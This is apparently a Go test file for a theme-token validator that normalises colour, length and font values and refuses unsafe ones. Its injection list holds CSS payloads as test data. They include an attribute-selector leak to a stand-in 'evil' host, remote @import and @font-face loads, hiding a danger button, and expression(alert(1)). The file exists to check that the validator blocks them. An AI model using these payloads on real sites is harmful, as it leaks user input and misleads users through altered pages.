// Copyright 2026 Agentum Cloud, LLC
// SPDX-License-Identifier: Apache-2.0

package theme

import (
	"reflect"
	"strings"
	"testing"
)

type tokenCase struct {
	name, group, key, in, want string // want is the normalised value; empty means refused
}

func runTokenCases(t *testing.T, cases []tokenCase, fonts ...string) {
	t.Helper()
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, err := CheckToken(c.group, c.key, c.in, fonts...)
			if c.want == "" {
				if err == nil {
					t.Fatalf("CheckToken(%s, %s, %q) = %q, want a refusal", c.group, c.key, c.in, got)
				}
				if got != "" {
					t.Errorf("a refusal returned the value %q", got)
				}
				if err.Error() == "" {
					t.Error("a refusal with no reason")
				}
				return
			}
			if err != nil {
				t.Fatalf("CheckToken(%s, %s, %q) refused: %v", c.group, c.key, c.in, err)
			}
			if got != c.want {
				t.Fatalf("CheckToken(%s, %s, %q) = %q, want %q", c.group, c.key, c.in, got, c.want)
			}
		})
	}
}

// The values marked (browse) are taken from the 40 community themes of docs/round-table-71/browse.md.
func TestColours(t *testing.T) {
	runTokenCases(t, []tokenCase{
		{"hex six (browse)", "light", "primary", "#aff33e", "#aff33e"},
		{"hex upper case", "light", "primary", "#AFF33E", "#aff33e"},
		{"hex three expands", "light", "primary", "#FFF", "#ffffff"},
		{"hex four expands", "light", "primary", "#abcd", "#aabbccdd"},
		{"hex eight", "light", "primary", "#11223344", "#11223344"},
		{"hex without hash (browse)", "light", "background", "F7F6F2", "#f7f6f2"},
		{"hex of a theme (browse)", "dark", "ring", "#6a8dd8", "#6a8dd8"},
		{"hsl modern (browse)", "light", "primary", "hsl(82.54 88.29% 59.80%)", "hsl(82.54 88.29% 59.8%)"},
		{"hsl modern 2 (browse)", "dark", "primary", "hsl(220.9 58.5% 63.1%)", "hsl(220.9 58.5% 63.1%)"},
		{"hsl commas", "light", "primary", "hsl(220, 14%, 96%)", "hsl(220 14% 96%)"},
		{"hsl alpha", "light", "primary", "hsl(220 14% 96% / 50%)", "hsl(220 14% 96% / 0.5)"},
		{"bare hsl triple (browse)", "light", "shadow-color", "220.9 58.5% 63.1%", "hsl(220.9 58.5% 63.1%)"},
		{"bare hsl triple with commas (browse)", "light", "shadow-color", "0, 0%, 0%", "hsl(0 0% 0%)"},
		{"bare triple of zeros (browse)", "light", "shadow-color", "0 0 0", "hsl(0 0% 0%)"},
		{"oklch (browse)", "dark", "destructive", "oklch(0.704 0.191 22.216)", "oklch(0.704 0.191 22.216)"},
		{"oklch grey (browse)", "dark", "destructive-foreground", "oklch(0.985 0 0)", "oklch(0.985 0 0)"},
		{"oklch upper case", "dark", "primary", "OKLCH(0.985 0 0)", "oklch(0.985 0 0)"},
		{"oklch percent and deg", "dark", "primary", "oklch(50% 0.2 250deg)", "oklch(0.5 0.2 250)"},
		{"oklch alpha", "dark", "primary", "oklch(0.5 0.2 250 / 50%)", "oklch(0.5 0.2 250 / 0.5)"},
		{"rgb", "light", "primary", "rgb(255 0 0)", "rgb(255 0 0)"},
		{"rgb percent", "light", "primary", "rgb(100%, 0%, 0%)", "rgb(255 0 0)"},
		{"rgba legacy", "light", "primary", "rgba(0,0,0,0.5)", "rgb(0 0 0 / 0.5)"},
		{"surrounding space", "light", "primary", "  #abc  ", "#aabbcc"},

		{"transparent (browse)", "light", "shadow-color", "transparent", ""},
		{"cut oklch (browse)", "light", "background", "oklch(0.97 0.001 106", ""},
		{"empty", "light", "primary", "", ""},
		{"a name", "light", "primary", "red", ""},
		{"currentcolor", "light", "primary", "currentcolor", ""},
		{"hex of five", "light", "primary", "#12345", ""},
		{"hex not hex", "light", "primary", "#gggggg", ""},
		{"oklch lightness over one", "light", "primary", "oklch(2 0 0)", ""},
		{"oklch chroma over the bound", "light", "primary", "oklch(0.5 0.9 0)", ""},
		{"oklch negative lightness", "light", "primary", "oklch(-0.1 0 0)", ""},
		{"hsl saturation over 100", "light", "primary", "hsl(0 120% 50%)", ""},
		{"rgb over 255", "light", "primary", "rgb(256 0 0)", ""},
		{"rgb mixed percent", "light", "primary", "rgb(100% 0 0)", ""},
		{"rgb two numbers", "light", "primary", "rgb(1 2)", ""},
		{"five numbers", "light", "primary", "hsl(1 2% 3% 4 5)", ""},
		{"alpha over one", "light", "primary", "oklch(0.5 0.2 250 / 2)", ""},
		{"empty alpha", "light", "primary", "oklch(0.5 0.2 250 / )", ""},
		{"two slashes", "light", "primary", "oklch(0.5 / 0.2 / 250)", ""},
		{"exponent", "light", "primary", "oklch(1e-1 0 0)", ""},
		{"infinity", "light", "primary", "oklch(Inf 0 0)", ""},
		{"hex float", "light", "primary", "oklch(0x1p-1 0 0)", ""},
		{"too long", "light", "primary", "oklch(0.5 0.2 250" + strings.Repeat(" ", 80) + ")", ""},
		{"a newline", "light", "primary", "#abc\n", "#aabbcc"}, // trimmed like any space
		{"a newline inside", "light", "primary", "oklch(0.5\n0.2 250)", ""},
		{"non ascii digit", "light", "primary", "oklch(0.5 0.２ 250)", ""},
	})
}

// The five injection forms of docs/round-table-71/adversary.md (the first line and the table, rows 1 to 5) go to every kind of token.
var injections = []struct{ name, value string }{
	{"1 url of the same origin", `};input[value^="s"]{background-image:url(http://evil/leak-s)}`},
	{"2 import", `};@import url(http://evil/x.css)`},
	{"3 font face", `};@font-face{src:url(http://evil/f.woff2)}body{font-family:Evil}`},
	{"4 hide the danger button", `};.danger{display:none}#prod{visibility:hidden}main::before{content:"…số tài khoản…"}`},
	{"5 comment", `oklch(0.5 0.2 250) /*`},
	{"the first example", `oklch(0.5 0.2 250);} .danger{display:none} main::before{content:"x"}`},
	{"var", `var(--x)`},
	{"calc", `calc(1px + 2px)`},
	{"url", `url(/x)`},
	{"expression", `expression(alert(1))`},
}

func TestNoInjectionPassesAnyToken(t *testing.T) {
	groups := []struct{ group, key string }{
		{"light", "primary"}, {"dark", "background"}, {"shared", "radius"}, {"shared", "letter-spacing"},
		{"shared", "shadow-blur"}, {"shared", "shadow-opacity"}, {"shared", "font-sans"}, {"shared", "font-mono"},
	}
	for _, in := range injections {
		for _, g := range groups {
			if got, err := CheckToken(g.group, g.key, in.value); err == nil {
				t.Errorf("injection %s passed %s %s as %q", in.name, g.group, g.key, got)
			}
			// wrapped in an allowed value: the whole value must match, so an allowed head does not carry a tail
			head := map[string]string{"radius": "1rem", "letter-spacing": "0", "shadow-blur": "4px", "shadow-opacity": "0.1",
				"font-sans": "Inter", "font-mono": "monospace", "primary": "#fff", "background": "#fff"}[g.key]
			if got, err := CheckToken(g.group, g.key, head+in.value); err == nil {
				t.Errorf("injection %s after %q passed %s %s as %q", in.name, head, g.group, g.key, got)
			}
		}
		// the same through Check: a theme with the injection in one place keeps the rest and names the token
		th := Theme{Light: Tokens{"primary": in.value, "ring": "#112233"}, Shared: Tokens{"radius": "1rem"}}
		clean, probs := Check(th)
		if len(probs) != 1 || probs[0].Path != "/light/primary" || probs[0].Token != "primary" || probs[0].Reason == "" {
			t.Errorf("injection %s: problems = %+v", in.name, probs)
		}
		if !reflect.DeepEqual(clean, Theme{Light: Tokens{"ring": "#112233"}, Shared: Tokens{"radius": "1rem"}}) {
			t.Errorf("injection %s: clean theme = %+v", in.name, clean)
		}
	}
}

func TestLengths(t *testing.T) {
	runTokenCases(t, []tokenCase{
		{"radius leading dot (browse)", "shared", "radius", ".5rem", "0.5rem"},
		{"radius 1rem (browse)", "shared", "radius", "1rem", "1rem"},
		{"radius 1.4rem (browse)", "shared", "radius", "1.4rem", "1.4rem"},
		{"radius .375rem (browse)", "shared", "radius", ".375rem", "0.375rem"},
		{"radius 0px (browse)", "shared", "radius", "0px", "0"},
		{"radius zero", "shared", "radius", "0", "0"},
		{"radius upper limit in px", "shared", "radius", "24px", "24px"},
		{"radius em", "shared", "radius", "1.5em", "1.5em"},
		{"radius over the limit", "shared", "radius", "1.51rem", ""},
		{"radius over in px", "shared", "radius", "25px", ""},
		{"radius negative", "shared", "radius", "-0.1rem", ""},
		{"radius without unit", "shared", "radius", "5", ""},
		{"radius percent", "shared", "radius", "50%", ""},
		{"radius viewport unit", "shared", "radius", "1vh", ""},
		{"radius calc", "shared", "radius", "calc(1rem)", ""},
		{"radius two values", "shared", "radius", "1rem 2rem", ""},
		{"radius semicolon", "shared", "radius", "1rem;", ""},
		{"spacing is no token", "shared", "spacing", "0.25rem", ""},

		{"tracking 0.5px (browse)", "shared", "letter-spacing", "0.5px", "0.5px"},
		{"tracking normal (browse)", "shared", "letter-spacing", "normal", ""},
		{"tracking -0.04em (browse)", "shared", "letter-spacing", "-0.04em", ""},
		{"tracking 0.1em (browse)", "shared", "letter-spacing", "0.1em", ""},
		{"tracking -0.025em", "shared", "letter-spacing", "-0.025em", "-0.025em"},
		{"tracking 0.05em", "shared", "letter-spacing", "0.05em", "0.05em"},
		{"tracking -0.6em (adversary row 9)", "shared", "letter-spacing", "-0.6em", ""},

		{"blur 32px", "shared", "shadow-blur", "32px", "32px"},
		{"blur 400px (adversary)", "shared", "shadow-blur", "400px", ""},
		{"offset -16px", "shared", "shadow-offset-x", "-16px", "-16px"},
		{"offset 17px", "shared", "shadow-offset-y", "17px", ""},
		{"spread 8px", "shared", "shadow-spread", "8px", "8px"},
		{"spread -9px", "shared", "shadow-spread", "-9px", ""},
	})
}

func TestNumbers(t *testing.T) {
	runTokenCases(t, []tokenCase{
		{"opacity", "shared", "shadow-opacity", "0.25", "0.25"},
		{"opacity bound", "shared", "shadow-opacity", "0.5", "0.5"},
		{"opacity leading dot", "shared", "shadow-opacity", ".1", "0.1"},
		{"opacity over", "shared", "shadow-opacity", "0.6", ""},
		{"opacity negative", "shared", "shadow-opacity", "-0.1", ""},
		{"opacity percent", "shared", "shadow-opacity", "10%", ""},
		{"opacity word", "shared", "shadow-opacity", "none", ""},
	})
}

func TestFonts(t *testing.T) {
	long := strings.Repeat("Inter, ", 40) + "sans-serif" // 290 characters: a stack has no character cap
	runTokenCases(t, []tokenCase{
		{"the shipped sans", "shared", "font-sans", "Inter, system-ui, sans-serif", "Inter, system-ui, sans-serif"},
		{"the shipped mono", "shared", "font-mono", "JetBrains Mono, ui-monospace, monospace", `"JetBrains Mono", ui-monospace, monospace`},
		{"case of a family", "shared", "font-sans", "inter, SANS-SERIF", "Inter, sans-serif"},
		{"single quotes", "shared", "font-mono", `'JetBrains Mono', monospace`, `"JetBrains Mono", monospace`},
		{"double quotes", "shared", "font-mono", `"JetBrains Mono", monospace`, `"JetBrains Mono", monospace`},
		{"a long stack of hosted families", "shared", "font-sans", long, long},
		{"generic only", "shared", "font-serif", "serif", "serif"},
		{"ui generics", "shared", "font-sans", "ui-sans-serif, ui-rounded", "ui-sans-serif, ui-rounded"},

		{"not hosted (browse)", "shared", "font-sans", "Outfit, sans-serif", ""},
		{"not hosted two words (browse)", "shared", "font-sans", "Plus Jakarta Sans, sans-serif", ""},
		{"system font name (browse)", "shared", "font-sans", "Segoe UI, sans-serif", ""},
		{"georgia (browse)", "shared", "font-serif", "Georgia, serif", ""},
		{"mono of tweakcn (browse)", "shared", "font-mono", `ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, "Liberation Mono", "Courier New", monospace`, ""},
		{"empty stack", "shared", "font-sans", "", ""},
		{"empty family", "shared", "font-sans", "Inter,,serif", ""},
		{"trailing comma", "shared", "font-sans", "Inter,", ""},
		{"open quote", "shared", "font-sans", `"Inter, serif`, ""},
		{"quote inside", "shared", "font-sans", `"In"ter", serif`, ""},
		{"quoted generic is a name", "shared", "font-sans", `"sans-serif"`, ""},
		{"semicolon", "shared", "font-sans", "Inter; color: red", ""},
		{"brace", "shared", "font-sans", "Inter } body {display:none}", ""},
		{"url", "shared", "font-sans", "Inter, url(http://evil/f.woff2)", ""},
		{"a family of 41 characters", "shared", "font-sans", strings.Repeat("a", 41), ""},
		{"inherit", "shared", "font-sans", "inherit", ""},
		{"non ascii", "shared", "font-sans", "Intér", ""},
	})
	t.Run("a family the application hosts", func(t *testing.T) {
		runTokenCases(t, []tokenCase{
			{"extra hosted", "shared", "font-sans", "Outfit, Inter, sans-serif", "Outfit, Inter, sans-serif"},
			{"extra with a space", "shared", "font-sans", "plus jakarta sans, serif", `"Plus Jakarta Sans", serif`},
			{"still refuses another", "shared", "font-sans", "Poppins, serif", ""},
		}, "Outfit", "Plus Jakarta Sans", `bad";}`)
	})
	t.Run("the reason names the family", func(t *testing.T) {
		_, err := CheckToken("shared", "font-sans", "Inter, Poppins, serif")
		if err == nil || !strings.Contains(err.Error(), "Poppins") {
			t.Fatalf("err = %v, want the family named", err)
		}
	})
}

func TestTheKeysOfEachGroup(t *testing.T) {
	runTokenCases(t, []tokenCase{
		{"a colour in light", "light", "ring", "#112233", "#112233"},
		{"a colour in dark", "dark", "chart-5", "#112233", "#112233"},
		{"a colour in shared", "shared", "primary", "#112233", ""},
		{"a length in a mode", "light", "radius", "1rem", ""},
		{"a font in a mode", "dark", "font-sans", "Inter", ""},
		{"an unknown key", "light", "evil", "#112233", ""},
		{"an unknown group", "mid", "primary", "#112233", ""},
		{"a css custom property name", "light", "--primary", "#112233", ""},
	})
}

func TestCheckNamesEveryRefusalAndKeepsTheRest(t *testing.T) {
	in := Theme{
		Light:  Tokens{"primary": "F7F6F2", "ring": "transparent", "nope": "#fff"},
		Dark:   Tokens{"primary": "oklch(0.5 0.2 250)"},
		Shared: Tokens{"radius": ".5rem", "font-sans": "Poppins", "primary": "#fff"},
	}
	got, probs := Check(in)
	want := Theme{
		Light:  Tokens{"primary": "#f7f6f2"},
		Dark:   Tokens{"primary": "oklch(0.5 0.2 250)"},
		Shared: Tokens{"radius": "0.5rem"},
	}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("clean = %+v, want %+v", got, want)
	}
	paths := map[string]string{}
	for _, p := range probs {
		paths[p.Path] = p.Token
		if p.Reason == "" {
			t.Errorf("%s: no reason", p.Path)
		}
	}
	wantPaths := map[string]string{"/light/ring": "ring", "/light/nope": "nope", "/shared/font-sans": "font-sans", "/shared/primary": "primary"}
	if !reflect.DeepEqual(paths, wantPaths) {
		t.Errorf("problems at %v, want %v", paths, wantPaths)
	}
	for i := 1; i < len(probs); i++ {
		if probs[i-1].Path > probs[i].Path {
			t.Errorf("problems are not sorted by path: %q before %q", probs[i-1].Path, probs[i].Path)
		}
	}
}

// What z0 ships passes its own grammar and comes back unchanged.
func TestThePresetsPassTheirOwnGrammar(t *testing.T) {
	for _, name := range Presets() {
		p, _ := Preset(name)
		got, probs := Check(p)
		if len(probs) != 0 {
			t.Errorf("%s: %+v", name, probs)
		}
		if !reflect.DeepEqual(got, p) {
			t.Errorf("%s: Check changed the preset", name)
		}
	}
}
